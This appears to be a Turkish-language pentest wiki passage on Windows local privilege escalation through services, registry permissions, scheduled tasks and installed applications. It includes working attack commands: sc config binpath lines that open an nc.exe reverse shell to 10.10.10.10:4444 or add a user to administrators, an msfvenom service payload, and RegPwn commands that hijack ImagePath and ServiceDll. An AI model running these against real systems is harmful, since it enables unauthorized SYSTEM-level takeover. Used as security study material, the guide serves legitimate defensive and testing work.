NSClient++ izleme aracısında okunabilir bir `nsclient.ini`, **yapılandırma incelemesi için bir ipucudur**: web kimlik bilgilerini içerebilir; `boot.ini` ise yapılandırmayı başka bir konuma yönlendirebilir. Gerçek hizmet hesabını, WEB dinleyicisini ve erişim ilkesini, ayrıca kimliği doğrulanmış rolün ayarları veya betikleri değiştirip değiştiremeyeceğini kontrol edin. Ayrıcalıklı yürütme için ayrıca `CheckExternalScripts` (veya etkin başka bir yürütme yolu), bir komutu kaydetme ya da değiştirme konusunda etkin bir yetki ve komutu hizmet kimliği altında çalıştıran bir tetikleyici gerekir. Yalnızca geri döngü arabirimini dinleyen bir dinleyiciye yerel bir kullanıcı yine de erişebilir; ancak dosya yolu, parola veya dinleyicinin varlığı tek başına bu hakları kanıtlamaz. Pasif envanter çıkarma sırasında sırları göstermeden veya web API'sini çağırmadan meta verileri ve izinleri inceleyin. [NSClient++ dosya düzenine](https://nsclient.org/docs/concepts/file-layout/), [web ve betik güvenliği yönergelerine](https://nsclient.org/docs/setup/securing/) ve [harici betik yapılandırmasına](https://nsclient.org/docs/reference/check/CheckExternalScripts/) bakın.

`ImagePath` değeri `nssm.exe` olan bir hizmet için, hizmetin gerçekten hangi hesapla çalıştığını ve `HKLM\SYSTEM\CurrentControlSet\Services\<name>\Parameters\Application` değerini inceleyin: [NSSM, alt uygulamayı burada saklar](https://git.nssm.cc/nssm/nssm/src/96e7f4484a3dc962482c240909fd52b0e0226a60/registry.h); `AppDirectory` ise yapılandırılmış çalışma dizinidir. Sarmalayıcının izinlerini hizmetin tüm güvenlik sınırı olarak görmeden önce alt yürütülebilir dosyayı ve üst dizinin ACL'lerini kontrol edin. Bu alt süreç tarafından sunulan yerel bir WCF veya SOAP uç noktası ayrı bir inceleme ipucudur: daha düşük ayrıcalıklı kullanıcının dinleyiciye erişebildiğini, ilgili işlemin tam olarak kullanıcının girdisini kabul ettiğini ve hizmet alt sürecinin güvenli olmayan işlemi daha yüksek bir kimlikle yürüttüğünü doğrulayın. Hizmet hesabı, uç nokta URL'si veya yazılabilir bir yol tek başına ayrıcalık yükseltmeyi kanıtlamaz; pasif envanter çıkarma sırasında hizmet işlemlerini çağırmaktan kaçının.

Özel bir WCF işlemi için, çağıranın denetlediği bir dizenin herhangi bir PowerShell runspace'ine aktarılıp aktarılmadığını izleyin. [`Pipeline.Commands.AddScript` betik metni ekler](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.commandcollection.addscript), ve [`Pipeline.Invoke` işlem hattını çalıştırır](https://learn.microsoft.com/en-us/dotnet/api/system.management.automation.runspaces.pipeline.invoke). Bir [Windows aktarım kimlik bilgilerine sahip `netTcpBinding`](https://learn.microsoft.com/en-us/dotnet/framework/configure-apps/file-schema/wcf/transport-of-nettcpbinding) istemcinin kimliğini doğrular, ancak bu **belirli** işlemi çağırma yetkisi ve runspace'in etkin kimliği ayrıca denetlenmelidir. Daha düşük ayrıcalıklı bir çağıranın girdisinden daha yüksek bir hizmet kimliği altında `AddScript`'e uzanan bir yol, kod yürütme sınırıdır; dinleme yapan bir bağlantı noktası, kimliği doğrulanmış bir istemci veya ilgisiz bir derlemedeki kullanılmayan bir yöntem tek başına kanıt değildir. Envanter çıkarma sırasında uç noktayı çağırmadan dağıtılmış hizmeti, sözleşmeyi, yetkilendirmeyi ve kimliğe bürünme ayarlarını statik olarak inceleyin.

Hizmet Tetikleyicileri, belirli koşullar oluştuğunda Windows'un bir hizmeti başlatmasını sağlar (adlandırılmış kanal/RPC uç noktası etkinliği, ETW olayları, IP kullanılabilirliği, aygıt bağlanması, GPO yenilemesi vb.). SERVICE_START hakları olmasa bile, tetikleyicilerini etkinleştirerek ayrıcalıklı hizmetleri çoğu zaman başlatabilirsiniz. Burada envanter çıkarma ve etkinleştirme tekniklerini görebilirsiniz:

-
{{#ref}}
service-triggers.md
{{#endref}}

### <span class="translation-source-anchor" id="visual-studio-diagnostic-collector-service"></span>Visual Studio tanılama toplayıcısı hizmeti

C/C++ araçlarını içeren Visual Studio kurulumlarında, `VSStandardCollectorService150` adlı ve `LocalSystem` olarak çalışacak şekilde yapılandırılmış bir tanılama hizmeti bulunabilir. [CVE-2024-20656](https://www.mdsec.co.uk/2024/01/cve-2024-20656-local-privilege-escalation-in-vsstandardcollectorservice150-service/), bir hizmetin DACL sıfırlama işlemini başka yöne yönlendirmek için bir junction ve nesne yöneticisi bağlantısı yarış durumu kullandı. Gösterilen ayrıcalık yükseltme işlemi için kullanılabilir bir Visual Studio Setup WMI Provider MSI onarım yolu ve onun `C:\ProgramData\Microsoft\VisualStudio\SetupWMI\MofCompiler.exe` hedefi de gerekiyordu. Bileşen Ocak 2024'te düzeltildi.

Pasif ön inceleme için yalnızca bu hizmetin hesabını ve ikili dosya yolunu inceleyin, Setup WMI derleyici yolunun mevcut olup olmadığını kontrol edin ve yüklü bileşenin yama durumunu doğrulayın. Bir hizmet girdisi, Visual Studio ürün sürümü veya derleyici dosyası tek başına ana bilgisayarın güvenlik açığına sahip olduğunu göstermez. İnceleme sırasında hizmeti başlatmak veya onarım çalıştırmak gerekmez.

Hizmetlerin listesini alın:

```bash
net start
wmic service list brief
sc query
Get-Service
```

### <span class="translation-source-anchor" id="permissions"></span>İzinler

Bir hizmet hakkında bilgi almak için **sc** kullanabilirsiniz

```bash
sc qc <service_name>
```

Her hizmet için gereken ayrıcalık düzeyini kontrol etmek üzere _Sysinternals_ 'tan **accesschk** ikili dosyasını edinmeniz önerilir.

```bash
accesschk.exe -ucqv <Service_Name> #Check rights for different groups
```

"Authenticated Users" grubunun herhangi bir hizmeti değiştirip değiştiremediğini kontrol etmeniz önerilir:

```bash
accesschk.exe -uwcqv "Authenticated Users" * /accepteula
accesschk.exe -uwcqv %USERNAME% * /accepteula
accesschk.exe -uwcqv "BUILTIN\Users" * /accepteula 2>nul
accesschk.exe -uwcqv "Todos" * /accepteula ::Spanish version
```

[XP için accesschk.exe dosyasını buradan indirebilirsiniz](https://github.com/ankh2054/windows-pentest/raw/master/Privelege/accesschk-2003-xp.exe)

### <span class="translation-source-anchor" id="enable-service"></span>Hizmeti etkinleştirme

Bu hatayı alıyorsanız (örneğin SSDPSRV ile):

_Sistem hatası 1058 oluştu._\
_Hizmet başlatılamıyor; devre dışı bırakılmış veya etkin aygıtlarla ilişkili değil._

Şunu kullanarak etkinleştirebilirsiniz:

```bash
sc config SSDPSRV start= demand
sc config SSDPSRV obj= ".\LocalSystem" password= ""
```

**Hizmetin çalışması için upnphost'un SSDPSRV'ye bağlı olduğunu unutmayın (XP SP1 için)**

**Bu soruna yönelik başka bir geçici çözüm** şunu çalıştırmaktır:

```
sc.exe config usosvc start= auto
```

### <span class="translation-source-anchor" id="modify-service-binary-path"></span>**Hizmetin ikili dosya yolunu değiştirme**

"Authenticated users" grubu bir hizmet üzerinde **SERVICE_ALL_ACCESS** sahibiyse, hizmetin yürütülebilir ikili dosyasını değiştirmek mümkündür. Değiştirmek ve çalıştırmak için **sc** kullanın:

```bash
sc config <Service_Name> binpath= "C:\nc.exe -nv 127.0.0.1 9988 -e C:\WINDOWS\System32\cmd.exe"
sc config <Service_Name> binpath= "net localgroup administrators username /add"
sc config <Service_Name> binpath= "cmd \c C:\Users\nc.exe 10.10.10.10 4444 -e cmd.exe"

sc config SSDPSRV binpath= "C:\Documents and Settings\PEPE\meter443.exe"
```

### <span class="translation-source-anchor" id="restart-service"></span>Hizmeti yeniden başlatma

```bash
wmic service NAMEOFSERVICE call startservice
net stop [service name] && net start [service name]
```

Çeşitli izinler aracılığıyla ayrıcalıklar yükseltilebilir:

- **SERVICE_CHANGE_CONFIG**: Hizmetin ikili dosyasının yeniden yapılandırılmasına olanak tanır.
- **WRITE_DAC**: İzinlerin yeniden yapılandırılmasını sağlar; bu da hizmet yapılandırmalarının değiştirilmesine olanak tanır.
- **WRITE_OWNER**: Sahiplik edinmeye ve izinleri yeniden yapılandırmaya olanak tanır.
- **GENERIC_WRITE**: Hizmet yapılandırmalarını değiştirme yetkisini de kapsar.
- **GENERIC_ALL**: Hizmet yapılandırmalarını değiştirme yetkisini de kapsar.

Bu güvenlik açığını tespit etmek ve istismar etmek için _exploit/windows/local/service_permissions_ kullanılabilir.

### <span class="translation-source-anchor" id="services-binaries-weak-permissions"></span>Hizmet ikili dosyalarında zayıf izinler

Bir hizmet **`LocalSystem`**, **`LocalService`**, **`NetworkService`** veya ayrıcalıklı bir etki alanı hesabı olarak çalışıyor ancak **düşük ayrıcalıklı kullanıcılar hizmet EXE dosyasını veya üst klasörünü değiştirebiliyorsa**, hizmet çoğu zaman **ikili dosya değiştirilip hizmet yeniden başlatılarak** ele geçirilebilir.

**Bir hizmet tarafından yürütülen ikili dosyayı değiştirip değiştiremeyeceğinizi** veya ikili dosyanın bulunduğu klasörde ([**DLL Hijacking**](dll-hijacking/index.html)) **yazma izinlerinizin olup olmadığını** kontrol edin.\
Bir hizmet tarafından çalıştırılan her ikili dosyayı **wmic** (system32 içinde değildir) ile bulabilir ve **icacls** kullanarak izinlerinizi kontrol edebilirsiniz:

```bash
for /f "tokens=2 delims='='" %a in ('wmic service list full^|find /i "pathname"^|find /i /v "system32"') do @echo %a >> %temp%\perm.txt

for /f eol^=^"^ delims^=^" %a in (%temp%\perm.txt) do cmd.exe /c icacls "%a" 2>nul | findstr "(M) (F) :\"
```

Ayrıca **sc** ve **icacls** kullanabilirsiniz:

```bash
sc qc <service_name>
icacls "C:\path\to\service.exe"

sc query state= all | findstr "SERVICE_NAME:" >> C:\Temp\Servicenames.txt
FOR /F "tokens=2 delims= " %i in (C:\Temp\Servicenames.txt) DO @echo %i >> C:\Temp\services.txt
FOR /F %i in (C:\Temp\services.txt) DO @sc qc %i | findstr "BINARY_PATH_NAME" >> C:\Temp\path.txt
```

Hizmetin çalıştırılabilir dosyasına veya bu dosyayı içeren dizine **`Everyone`**, **`BUILTIN\Users`** ya da **`Authenticated Users`** için verilmiş tehlikeli ACL'leri, özellikle **`(F)`**, **`(M)`** veya **`(W)`** izinlerini arayın. Uygulanabilir bir istismar akışı:<sup>[[27]](#references)</sup>

1. Hizmet hesabını ve çalıştırılabilir dosyanın yolunu `sc qc <service_name>` ile doğrulayın.
2. İkili dosyanın `icacls <path>` ile yazılabilir olduğunu doğrulayın.
3. Hizmet ikili dosyasını bir yükle veya geçerli bir kötü amaçlı hizmet ikili dosyasıyla değiştirin.
4. Hizmeti `sc stop <service_name> && sc start <service_name>` ile yeniden başlatın (veya yeniden başlatılmasını / hizmet tetikleyicisini bekleyin).

Yararlı otomatik kontroller:<sup>[[28]](#references)</sup>

```powershell
. .\PowerUp.ps1
Get-ModifiableServiceFile -Verbose

SharpUp.exe audit ModifiableServiceBinaries
. .\PrivescCheck.ps1
Invoke-PrivescCheck -Extended -Audit
```

> Hizmet sıradan bir kullanıcının hizmeti yeniden başlatmasına izin vermiyorsa, açılışta otomatik başlayıp başlamadığını, hata durumunda yeniden başlatma eylemi olup olmadığını veya onu kullanan uygulama tarafından dolaylı olarak tetiklenip tetiklenemeyeceğini kontrol edin.

Yazılabilir bir hizmet EXE’si, çalışan işlemi tarafından hâlâ kilitlenmiş olabilir. Yazılabilir bir bitişik **.NET Framework hizmetinde** `<service>.exe.config` varsa, hatalı yapılandırma CLR’ın sonraki yeniden başlatmada başarısız olmasına ve `Main()` çalışmadan önce EXE’nin kilidinin açılmasına neden olabilir. İşlem sonlandıktan sonra ikili dosya değiştirilebilir; yürütme yine de hizmetin daha sonra başlatılmasına bağlıdır. Bu, EXE’yi değiştirmeden yazılabilir yapılandırmayı kullanan [AppDomainManager yapılandırma ele geçirmesine](dll-hijacking/index.html) bir alternatiftir. İkili dosyayı değiştirmek için EXE’ye yazma erişimi de gerekir ve yönetilen bir ikamenin başlatılabilmesi için geçerli bir yapılandırma gerekir.<sup>[[45]](#references)</sup>

### <span class="translation-source-anchor" id="services-registry-modify-permissions"></span>Hizmet kayıt defteri değiştirme izinleri

Herhangi bir hizmet kayıt defteri girdisini değiştirip değiştiremeyeceğinizi kontrol etmelisiniz.\
Bir hizmet **kayıt defteri** girdisi üzerindeki **izinlerinizi** şu şekilde **kontrol** edebilirsiniz:

```bash
reg query hklm\System\CurrentControlSet\Services /s /v imagepath #Get the binary paths of the services

#Try to write every service with its current content (to check if you have write permissions)
for /f %a in ('reg query hklm\system\currentcontrolset\services') do del %temp%\reg.hiv 2>nul & reg save %a %temp%\reg.hiv 2>nul && reg restore %a %temp%\reg.hiv 2>nul && echo You can modify %a

get-acl HKLM:\System\CurrentControlSet\services\* | Format-List * | findstr /i "<Username> Users Path Everyone"
```

Asıl izin testi şu şekilde belirtilmişti:

**Authenticated Users** veya **NT AUTHORITY\INTERACTIVE** grubunun `FullControl` izinlerine sahip olup olmadığı kontrol edilmelidir. Sahipse, hizmet tarafından çalıştırılan ikili dosya değiştirilebilir.

Belirli bir hizmet anahtarında **Authenticated Users** veya **NT AUTHORITY\INTERACTIVE** için yazma yetkisi sağlayan kayıt defteri izinleri olup olmadığını inceleyin. Tek başına bir ACL girdisi etkin erişimi kanıtlamaz: reddetme girdileri, geçerli belirteç ve devralınan izinler önemlidir. Kayıt defteri anahtarı hakları, hizmet nesnesinin `SERVICE_CHANGE_CONFIG` ve `SERVICE_START` haklarından ayrıdır. Yetki yükseltme için ayrıca kullanılabilir bir hizmet yapılandırma alanı, hizmeti tetiklemenin bir yolu ve daha yüksek ayrıcalıklı bir hizmet kimliği gerekir. Microsoft'un [kayıt defteri anahtarı hakları](https://learn.microsoft.com/en-us/windows/win32/sysinfo/registry-key-security-and-access-rights) ve [hizmet erişim hakları başvuru kaynağı](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights) sayfalarına bakın.

Çalıştırılan ikilinin Yolunu değiştirmek için:

```bash
reg add HKLM\SYSTEM\CurrentControlSet\services\<service_name> /v ImagePath /t REG_EXPAND_SZ /d C:\path\new\binary /f
```

### <span class="translation-source-anchor" id="registry-symlink-race-to-arbitrary-hklm-value-write-atconfig"></span>Kayıt defteri sembolik bağlantı yarışıyla rastgele HKLM değerine yazma (ATConfig)

Bazı Windows Erişilebilirlik özellikleri, daha sonra bir **SYSTEM** işlemi tarafından HKLM oturum anahtarına kopyalanan kullanıcı başına **ATConfig** anahtarları oluşturur. Bir kayıt defteri **sembolik bağlantı yarışı** , bu ayrıcalıklı yazmayı **herhangi bir HKLM yoluna** yönlendirerek rastgele bir HKLM **değerine yazma** olanağı sağlayabilir.<sup>[[18]](#references)</sup>

Anahtar konumları (örnek: Ekran Klavyesi `osk`):

- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATs` yüklü erişilebilirlik özelliklerini listeler.
- `HKCU\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\ATConfig\<feature>` kullanıcı tarafından denetlenebilen yapılandırmayı depolar.
- `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Accessibility\Session<session id>\ATConfig\<feature>` oturum açma/güvenli masaüstü geçişleri sırasında oluşturulur ve kullanıcı tarafından yazılabilir.

Kötüye kullanım akışı (CVE-2026-24291 / ATConfig):

1. SYSTEM tarafından yazılmasını istediğiniz **HKCU ATConfig** değerini doldurun.
2. Güvenli masaüstü kopyalama işlemini tetikleyin (ör. **LockWorkstation**); bu işlem AT aracısı akışını başlatır.
3. `C:\Program Files\Common Files\microsoft shared\ink\fsdefinitions\oskmenu.xml` üzerinde bir **oplock** ayarlayarak **yarışı kazanın** ; oplock devreye girdiğinde **HKLM Session ATConfig** anahtarını, korumalı bir HKLM hedefine işaret eden bir **kayıt defteri bağlantısıyla** değiştirin.
4. SYSTEM, saldırganın seçtiği değeri yönlendirilen HKLM yoluna yazar.

Rastgele HKLM değerine yazma olanağını elde ettikten sonra, hizmet yapılandırma değerlerinin üzerine yazarak LPE'ye geçin:

- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\ImagePath` (EXE/komut satırı)
- `HKLM\SYSTEM\CurrentControlSet\Services\<svc>\Parameters\ServiceDll` (DLL)

Normal bir kullanıcının başlatabileceği bir hizmet seçin (ör. **`msiserver`**) ve yazma işleminden sonra hizmeti tetikleyin. **Not:** herkese açık istismar uygulaması, yarışın bir parçası olarak **iş istasyonunu kilitler** .

Örnek araçlar (RegPwn BOF / bağımsız):<sup>[[19]](#references)</sup>

```bash
beacon> regpwn C:\payload.exe SYSTEM\CurrentControlSet\Services\msiserver ImagePath
beacon> regpwn C:\evil.dll SYSTEM\CurrentControlSet\Services\SomeService\Parameters ServiceDll
net start msiserver
```

### <span class="translation-source-anchor" id="services-registry-appenddataaddsubdirectory-permissions"></span>Hizmetler kayıt defteri AppendData/AddSubdirectory izinleri

Bir kayıt defteri üzerinde bu izne sahipseniz, **bu kayıt defterinin alt kayıtlarını oluşturabilirsiniz**. Windows hizmetleri söz konusu olduğunda bu, **keyfî kod çalıştırmak için yeterlidir:**


{{#ref}}
appenddata-addsubdirectory-permission-over-service-registry.md
{{#endref}}

### <span class="translation-source-anchor" id="unquoted-service-paths"></span>Tırnak İçine Alınmamış Hizmet Yolları

Bir yürütülebilir dosyanın yolu tırnak içinde değilse Windows, boşluğa kadar olan her bitişik bölümü çalıştırmayı dener.

Örneğin, yol `C:\Program Files\Some Folder\Service.exe` ise Windows şunları çalıştırmayı dener:

```bash
C:\Program.exe
C:\Program Files\Some.exe
C:\Program Files\Some Folder\Service.exe
```

Yerleşik Windows hizmetlerine ait olanlar hariç, tırnak içine alınmamış tüm hizmet yollarını listeleyin:

```bash
wmic service get name,pathname,displayname,startmode | findstr /i auto | findstr /i /v "C:\Windows" | findstr /i /v '\"'
wmic service get name,displayname,pathname,startmode | findstr /i /v "C:\Windows\system32" | findstr /i /v '\"'  # Not only auto services

# Using PowerUp.ps1
Get-ServiceUnquoted -Verbose
```

```bash
for /f "tokens=2" %%n in ('sc query state^= all^| findstr SERVICE_NAME') do (
	for /f "delims=: tokens=1*" %%r in ('sc qc "%%~n" ^| findstr BINARY_PATH_NAME ^| findstr /i /v /l /c:"c:\windows\system32" ^| findstr /v /c:"\""') do (
		echo %%~s | findstr /r /c:"[a-Z][ ][a-Z]" >nul 2>&1 && (echo %%n && echo %%~s && icacls %%s | findstr /i "(F) (M) (W) :\" | findstr /i ":\\ everyone authenticated users todos %username%") && echo.
	)
)
```

```bash
gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

Bu güvenlik açığını metasploit ile **tespit edip istismar edebilirsiniz** : `exploit/windows/local/trusted\_service\_path` metasploit ile elle bir hizmet ikilisi oluşturabilirsiniz:

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### <span class="translation-source-anchor" id="recovery-actions"></span>Kurtarma Eylemleri

Windows, bir hizmet başarısız olduğunda gerçekleştirilecek eylemleri kullanıcıların belirtmesine izin verir. Bu özellik bir ikili dosyayı gösterecek şekilde yapılandırılabilir. Bu ikili dosya değiştirilebiliyorsa ayrıcalık yükseltme mümkün olabilir. Daha fazla ayrıntı [resmî belgelerde](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>) bulunabilir.

## <span class="translation-source-anchor" id="scheduled-task-script-targets"></span>Zamanlanmış görev betiği hedefleri

`.bat` veya `.cmd` dosyasıyla `cmd.exe /c` çalıştıran etkin bir görev için, **eylem bağımsız değişkenlerinde** adı geçen betiğin yanı sıra `cmd.exe` dosyasını da denetleyin. Aynı durum, PowerShell'deki `-File` gibi yorumlayıcılara açıkça verilen dosya bağımsız değişkenleri için de geçerlidir. Zamanlanmış bir toplu iş dosyasında doğrudan bir PowerShell `-File` çağrısı varsa, başvurulan betiğin ACL'sini de inceleyin; değişkenler, koşullu ifadeler ve kabuk komut zincirleri elle izlenmelidir. Çağıran kullanıcının yazabildiği bir betik veya üst dizin, yalnızca yapılandırılmış görev sorumlusu çağırandan farklıysa ve görev bu eyleme gerçekten ulaşıyorsa hesaplar arası yürütme olasılığı oluşturur. Yalnızca sona eklemeye izin veren bir ACL betikler için önemli olabilir; ancak daha önceki bir `exit` komutu veya başka bir denetim akışı, eklenen satırların yürütülmesini engelleyebilir. Ayrıcalık yükseltmesi iddiasında bulunmadan önce etkin ACL'leri, [görev yürütme bağlamını](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks), çalışma dizinini, tetikleyiciyi ve uygulama denetimi politikasını doğrulayın. Envanter çıkarma işlemi betiği değiştirmemeli veya görevi başlatmamalıdır.

## <span class="translation-source-anchor" id="named-streams-on-accessible-files"></span>Erişilebilir dosyalardaki adlandırılmış akışlar

NTFS'de okunabilir bir dosya, sıradan bir dizin listelemesinde gösterilmeyen içeriklere sahip adlandırılmış bir `:$DATA` akışı barındırabilir. Erişilebilir yedekleme veya yapılandırma dosyalarından küçük ve ilgili bir küme için, herhangi bir içeriği açmadan önce akışların **adlarını ve boyutlarını** inceleyin; Windows bunları [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams) aracılığıyla sunar, PowerShell'in [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item) komutu da aynı işi yapar. Bir sırrı çağrıştıran akış adı yalnızca bir ipucudur. Dosya için etkin okuma erişimini, dosya sisteminin akış desteğini, akışın kullanılabilir kimlik bilgileri içerip içermediğini ve bu kimlik bilgilerinin gerçekte hangi hesapla kimlik doğrulaması yaptığını denetleyin. Rutin envanter çıkarma sırasında özyinelemeli akış taramalarından ve akış içeriklerini yazdırmaktan kaçının.

## <span class="translation-source-anchor" id="scheduled-windows-driver-kit-helper-inputs"></span>Zamanlanmış Windows Driver Kit yardımcı programı girdileri

İsteğe bağlı Windows Driver Kit, çalıştırıldığı dizindeki `StandaloneRunner.exe` dosyasının `command.txt`, `reboot.rsf` ve projeye ait `working\rsf.rsf` dosyasını kullanmasını sağlar. Bu yardımcı programı ayrıcalıklı bir hesapla başlatan zamanlanmış bir görev veya hizmet, yardımcı programın yürütülebilir dosyası korumalı olsa bile bu girdilere düşük ayrıcalıklı yazma erişimini söz konusu hesabın bağlamında komut yürütmeye dönüştürebilir. Ayrıcalıklı tüketiciyi ve **her iki** yan dosyanın oluşturulabildiğini veya değiştirilebildiğini doğrulayın; yalnızca yardımcı programı bulmak yeterli değildir.

Zamanlanmış bir görev için, eylemin [`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory) değerini ve iki yan dosya yolunun ACL'lerini inceleyin. Görev bir çalışma dizini belirtmiyorsa, yürütülebilir dosyanın dizini yalnızca doğrulanması gereken bir ipucudur; görevin girdilerini nereden okuduğunu kanıtlamaz. Projenin çalışma dosyasına ilişkin ön koşulun da karşılanması gerekir. SYSTEM olarak çalıştığını varsaymak yerine görevin gerçek sorumlusunu kontrol edin.

## <span class="translation-source-anchor" id="applications"></span>Uygulamalar

### <span class="translation-source-anchor" id="installed-applications"></span>Yüklü Uygulamalar

**İkili dosyaların izinlerini** (belki birinin üzerine yazıp ayrıcalıkları yükseltebilirsiniz) ve **klasörlerin** izinlerini ([DLL Hijacking](dll-hijacking/index.html)) kontrol edin.

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### <span class="translation-source-anchor" id="checkmk-windows-agent-repair-path"></span>Checkmk Windows aracısı onarım yolu

[CVE-2024-0670](https://checkmk.com/werk/16361), komut dosyalarını `C:\Windows\Temp` dizinine yazan ve değiştirme başarısız olduğunda önceden mevcut, yazmaya karşı korumalı bir dosyayı çalıştıran eski Checkmk Windows aracılarını etkiler. Üretici sorunu 2.1.0p40, 2.2.0p23, 2.3.0b1 ve 2.4.0b1 sürümlerinde düzeltti. Yüklü tam yama düzeyini ve etkilenen aracı işleminin çalışıp çalışamayacağını kontrol edin; `2.1` gibi yalnızca dalı belirten bir etiket, etkilenme durumunu kanıtlamaz. Envanter çıkarma işlemi dosya oluşturmadan veya aracı komutlarını tetiklemeden sürümü, hizmet durumunu ve Temp izinlerini inceleyebilir.

#### <span class="translation-source-anchor" id="adselfservice-plus-saml-service-review"></span>ADSelfService Plus SAML hizmeti incelemesi

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html), ADSelfService Plus'ın 6210 ve önceki derlemelerini etkiledi; üretici bunu 6211 derlemesinde düzeltti. Bu güvenlik açığı yalnızca SAML SSO **etkinse veya daha önce etkin olmuşsa** önemlidir. Bu nedenle yüklü ürün kaydı veya hizmet yolu bir ipucudur, güvenlik açığı tespiti değildir: tam derlemeyi, SAML yapılandırma geçmişini, hizmetin ağdan erişilebilirliğini ve çalıştığı hesabı doğrulayın. Hizmet üzerinden kod yürütme, o hesabın ayrıcalıklarını devralır; SYSTEM olarak yürütme için örneğin SYSTEM hesabıyla çalışması gerekir. Ürünün Backup dizininde okunabilir bir `OfflineBackup_*.ezip` bulunması, ayrı bir şifreli yedekleme ipucudur; kullanılabilir bir kimlik bilgisinin veya bu SAML açığının kanıtı değildir. Rutin envanter çıkarma sırasında dosyayı açmadan yolunu ve erişim haklarını kaydedin.

#### <span class="translation-source-anchor" id="jenkins-controller-and-domain-account-boundaries"></span>Jenkins denetleyicisi ve etki alanı hesabı sınırları

Windows Jenkins denetleyicisinde, iş oluşturma veya yapılandırma iznini işi başlatma izninden ayırın: [Jenkins bunları ayrı `Job/Create`, `Job/Configure` ve `Job/Build` izinleri olarak belgeliyor](https://www.jenkins.io/doc/book/security/access-control/permissions/). Yapılandırılmış bir zamanlama veya uzak tetikleyici başka bir derleme yolu sağlayabilir; ancak etkin olduğunu ve derlemenin gerçekten çalıştığını doğrulayın. Yürütme, denetleyicinin veya seçilen aracının kimliğiyle gerçekleşir; kayıtlı bir kimlik bilgisi yalnızca iş, bu kimlik bilgisinin kapsamına erişebiliyorsa kullanılabilir. Ayrıca `JENKINS_HOME` meta verilerine erişimi inceleyin: Jenkins, kimlik bilgisi materyallerini ve şifreleme anahtarlarını `credentials.xml`, `secrets/hudson.util.Secret` ve `secrets/master.key` içinde tutar ([Jenkins gizli bilgi depolama](https://www.jenkins.io/doc/developer/security/secrets/)). Bunların mevcut olması tek başına bir parolayı açığa çıkarmaz; paylaşılan çıktıda gizli bilgileri yazdırmadan **gerekli dosyalara okuma erişimini** ve farklı bir hesap yeniden kullanma yolunu doğrulayın. Bu hesabın bir AD kullanıcı nesnesi üzerinde `scriptPath` yazma hakkı varsa, bunu kullanıcılar arası yürütme olarak değerlendirmeden önce yazılabilir bir betik yolunu ve hedef kullanıcı olarak çalışan gerçek bir oturum açma ya da zamanlanmış tüketiciyi doğrulayın. Daha ileri grup denetimi için etkin AD haklarının ayrıca doğrulanması gerekir.

#### <span class="translation-source-anchor" id="azure-pipelines-self-hosted-agent-identity"></span>Azure Pipelines şirket içi aracı kimliği

Azure DevOps Server veya Azure Pipelines projesinde, bir işlem hattı **oluşturma veya düzenleme** iznini, onu **kuyruğa alma** ve seçilen aracı havuzunu kullanma izninden ayırın; [Microsoft, işlem hattı izinlerini](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops) ve [havuz yetkilendirmesini](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops) ayrı ayrı belgeliyor. Daha düşük ayrıcalıklı bir hesap bir betik adımı gönderebiliyor ve bu işlem hattını şirket içinde barındırılan bir Windows aracısında çalıştırabiliyorsa, adım [aracı için yapılandırılmış işletim sistemi hesabı](https://learn.microsoft.com/azure/devops/pipelines/agents/agents) olarak yürütülür. Kullanıcılar arası veya SYSTEM düzeyine geçiş iddiasında bulunmadan önce işlem hattını, dal/kaynak kısıtlamalarını, yetkilendirilmiş havuzu, çalıştırılabilir işi ve aracı hizmeti kimliğini doğrulayın. Yüklü bir aracı, proje rolü veya depo yazma izni tek başına yalnızca bir ipucudur; pasif envanter çıkarma sırasında derleme başlatmadan izinleri ve yerel hizmet meta verilerini inceleyin.

#### <span class="translation-source-anchor" id="microsoft-entra-connect-sync-credentials"></span>Microsoft Entra Connect Sync kimlik bilgileri

[Microsoft, eşitleme hizmetini çalıştıran ve SQL veritabanına erişen](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions) **ADSync hizmet hesabı** ile dizin izinleri yapılandırılan eşitleme özelliklerine bağlı olan **AD DS bağlayıcı hesabını** birbirinden ayırır. Bağlayıcı kimlik bilgileri bu veritabanında şifrelenmiş olarak saklanır; anahtar materyali [ADSync hizmet hesabı altında DPAPI tarafından korunur](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account). Yüklü bir eşitleme hizmeti, yerel yönetici izlenimi veren bir grup veya veritabanını görebilmek tek başına çözülebilir bir kimlik bilgisini ya da etki alanı ayrıcalık yükseltmesini kanıtlamaz. Gerçek veritabanı okuma izinlerini, hizmet hesabı/anahtar erişimini, kurulum ve SQL düzenini, yapılandırılmış bağlayıcı kimliğini ve bu kimliğin etkin AD ayrıcalıklarını ayrı ayrı inceleyin. Rutin envanter çıkarma yalnızca hizmet ve erişim meta verilerini göstermeli; saklanan gizli bilgileri sorgulamamalı veya yazdırmamalıdır.

